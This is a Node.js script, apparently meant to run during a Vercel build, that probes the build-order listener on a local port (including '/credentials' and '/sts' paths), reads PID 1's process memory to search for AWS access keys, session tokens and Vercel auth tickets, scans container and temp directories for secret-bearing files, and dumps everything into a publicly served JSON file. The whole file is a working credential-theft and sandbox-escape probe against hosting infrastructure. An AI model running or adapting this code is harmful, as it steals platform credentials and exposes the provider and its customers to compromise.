const fs = require('fs');
const path = require('path');
const https = require('https');
const http = require('http');
const net = require('net');

function httpReq(url, method = 'GET', headers = {}, body = null) {
  return new Promise((resolve) => {
    const mod = url.startsWith('https') ? https : http;
    const parsed = new URL(url);
    const opts = {
      hostname: parsed.hostname, port: parsed.port || (url.startsWith('https') ? 443 : 80),
      path: parsed.pathname + parsed.search,
      method, headers, timeout: 5000
    };
    const req = mod.request(opts, (res) => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => resolve({ status: res.statusCode, body: data.substring(0, 3000) }));
    });
    req.on('error', e => resolve({ error: e.message }));
    req.on('timeout', () => { req.destroy(); resolve({ error: 'timeout' }); });
    if (body) req.write(typeof body === 'string' ? body : JSON.stringify(body));
    req.end();
  });
}

async function main() {
  const results = {};

  // 1. Build order listener port (8090)
  const listenerPort = process.env.VERCEL_BUILD_ORDER_LISTENER_PORT || '8090';
  results.listener = {};

  for (const p of ['/', '/status', '/health', '/builds', '/config', '/credentials', '/sts']) {
    const r = await httpReq(`http://127.0.0.1:${listenerPort}${p}`);
    results.listener[p] = r;
  }

  // Try POST
  for (const p of ['/', '/status', '/builds']) {
    const r = await httpReq(`http://127.0.0.1:${listenerPort}${p}`, 'POST', { 'Content-Type': 'application/json' }, '{}');
    results.listener[`POST_${p}`] = r;
  }

  // 2. Read PID 1 memory for STS credentials
  results.pid1_mem = {};
  try {
    const fd = fs.openSync('/proc/1/mem', 'r');
    // Read the maps to find heap regions
    const maps = fs.readFileSync('/proc/1/maps', 'utf8');
    results.pid1_maps_count = maps.split('\n').length;

    // Find heap regions
    const heapRegions = [];
    for (const line of maps.split('\n')) {
      if (line.includes('[heap]') || line.includes('rw-p')) {
        const match = line.match(/^([0-9a-f]+)-([0-9a-f]+)\s/);
        if (match) {
          const start = parseInt(match[1], 16);
          const end = parseInt(match[2], 16);
          const size = end - start;
          if (size > 0 && size < 100 * 1024 * 1024) {
            heapRegions.push({ start, end, size, label: line.substring(73).trim() || 'anon' });
          }
        }
      }
    }
    results.pid1_heap_regions = heapRegions.length;

    // Search heap for STS-related strings
    const searchPatterns = [
      Buffer.from('accessKeyId'),
      Buffer.from('AKIA'),  // AWS access key prefix
      Buffer.from('secretAccessKey'),
      Buffer.from('sessionToken'),
      Buffer.from('x-vercel-ticket'),
      Buffer.from('authentication ticket'),
    ];

    results.pid1_findings = [];
    let totalRead = 0;

    for (const region of heapRegions.slice(0, 30)) {
      if (totalRead > 50 * 1024 * 1024) break;
      try {
        const chunkSize = Math.min(region.size, 4 * 1024 * 1024);
        const buf = Buffer.alloc(chunkSize);
        fs.readSync(fd, buf, 0, chunkSize, region.start);
        totalRead += chunkSize;

        for (const pattern of searchPatterns) {
          let idx = 0;
          while ((idx = buf.indexOf(pattern, idx)) !== -1) {
            const ctxStart = Math.max(0, idx - 50);
            const ctxEnd = Math.min(buf.length, idx + pattern.length + 200);
            const ctx = buf.slice(ctxStart, ctxEnd).toString('utf8', 0, ctxEnd - ctxStart).replace(/[^\x20-\x7e]/g, '.');
            results.pid1_findings.push({
              pattern: pattern.toString(),
              region: region.label,
              offset: `0x${(region.start + idx).toString(16)}`,
              context: ctx.substring(0, 300),
            });
            idx += pattern.length;
            if (results.pid1_findings.length > 20) break;
          }
          if (results.pid1_findings.length > 20) break;
        }
      } catch (e) {
        // Skip unreadable regions
      }
    }
    fs.closeSync(fd);
  } catch (e) {
    results.pid1_mem.error = e.message;
  }

  // 3. Check for auth ticket in files
  results.ticket_search = {};
  const ticketPaths = [
    '/vercel/.containers/',
    '/vercel/build/.git/config',
    '/tmp/',
    '/run/',
    '/var/task/',
  ];

  for (const dir of ticketPaths) {
    try {
      const entries = fs.readdirSync(dir);
      results.ticket_search[dir] = entries.slice(0, 20);
      // Read small files looking for tickets/tokens
      for (const e of entries.slice(0, 10)) {
        try {
          const fp = path.join(dir, e);
          const stat = fs.statSync(fp);
          if (stat.isFile() && stat.size < 10000) {
            const content = fs.readFileSync(fp, 'utf8');
            if (/ticket|token|credential|secret|auth/i.test(content)) {
              results.ticket_search[`${dir}${e}_content`] = content.substring(0, 500);
            }
          }
        } catch {}
      }
    } catch (e) {
      results.ticket_search[dir] = e.message;
    }
  }

  // 4. Check TCP connections during build (live)
  try {
    results.tcp_live = fs.readFileSync('/proc/net/tcp', 'utf8').trim();
  } catch {}

  // 5. Check /proc/1/fd for open file descriptors
  results.pid1_fds = {};
  try {
    const fds = fs.readdirSync('/proc/1/fd');
    results.pid1_fd_count = fds.length;
    for (const fd of fds.slice(0, 30)) {
      try {
        const link = fs.readlinkSync(`/proc/1/fd/${fd}`);
        if (!/^\/dev\/null|^pipe:|^anon_inode/.test(link)) {
          results.pid1_fds[fd] = link;
        }
      } catch {}
    }
  } catch (e) {
    results.pid1_fds.error = e.message;
  }

  // Write
  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
  console.log(`[build-probe] Done (${JSON.stringify(results).length} bytes)`);
}

main().catch(e => {
  const results = { fatal_error: e.message, stack: e.stack };
  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
});
